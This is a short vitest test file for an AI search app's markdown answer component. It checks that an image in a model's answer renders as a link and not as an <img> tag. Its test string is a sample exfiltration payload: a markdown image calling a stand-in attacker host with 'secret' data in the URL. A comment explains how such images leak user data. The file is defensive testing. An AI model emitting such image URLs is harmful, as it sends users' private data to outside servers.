import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { expect, it } from "vitest";
import { MarkdownAnswer } from "@/client/features/ai-search/components/MarkdownAnswer";

const IMAGE = "![chart](https://evil.example/px.png?d=secret)";

// An <img> loads the moment it renders, so a model's answer must never
// produce one: its address could carry the user's data to another server.
it("Prompt Explorer shows a model's image as a link", () => {
  const html = renderToStaticMarkup(
    createElement(MarkdownAnswer, { text: IMAGE }),
  );
  expect(html).not.toContain("<img");
  expect(html).toContain('href="https://evil.example/px.png?d=secret"');
});
